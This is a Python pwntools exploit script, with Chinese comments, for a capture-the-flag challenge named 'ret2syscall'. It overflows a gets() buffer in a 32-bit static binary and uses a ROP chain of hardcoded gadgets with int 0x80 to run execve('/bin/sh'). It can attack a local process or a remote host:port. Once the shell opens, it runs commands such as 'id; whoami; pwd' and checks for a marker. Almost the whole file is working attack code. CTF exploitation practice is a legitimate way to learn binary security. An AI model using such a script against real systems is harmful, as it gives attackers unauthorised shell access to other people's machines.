#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2syscall —— 无 system() 时直接构造 execve 系统调用。

赛题条件（32 位 / 静态链接 / Partial RELRO / 无 Canary / NX / 无 PIE）：
    main() 中 gets(buf) 溢出；程序里没有 system，但静态链接进大量代码，
    .rodata 中存在 "/bin/sh"，并且可以找到控制 eax/ebx/ecx/edx 的 gadget 与 int 0x80。

利用思路（32 位系统调用约定：eax=调用号，ebx/ecx/edx 依次为参数）：
    execve("/bin/sh", NULL, NULL)  =>  eax=0xb, ebx="/bin/sh", ecx=0, edx=0
    padding + pop_eax_ret + 0xb
            + pop_edx_ecx_ebx_ret + 0 + 0 + binsh
            + int_0x80

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_ret2syscall.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2syscall"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112

# ROPgadget --binary ret2syscall --only "pop|ret|int"
POP_EAX_RET = 0x080BB196             # pop eax ; ret
POP_EDX_ECX_EBX_RET = 0x0806EB90     # pop edx ; pop ecx ; pop ebx ; ret
INT_0X80 = 0x08049421                # int 0x80


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)  # 等待目标真正进入 shell，避免把后续命令送进上一次 gets 的缓冲区
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    bin_sh = next(elf.search(b"/bin/sh"))
    log.info(f"pop eax;ret={hex(POP_EAX_RET)}  pop edx;ecx;ebx;ret={hex(POP_EDX_ECX_EBX_RET)}  int 0x80={hex(INT_0X80)}")
    log.info(f"'/bin/sh' = {hex(bin_sh)}")

    payload = flat(
        b"A" * OFFSET,
        POP_EAX_RET, 0xB,                          # eax = 11 (execve)
        POP_EDX_ECX_EBX_RET, 0, 0, bin_sh,         # edx=0, ecx=0, ebx="/bin/sh"
        INT_0X80,                                  # 触发系统调用
    )
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"plan to do?")
    io.sendline(payload)
    get_shell(io)


if __name__ == "__main__":
    main()
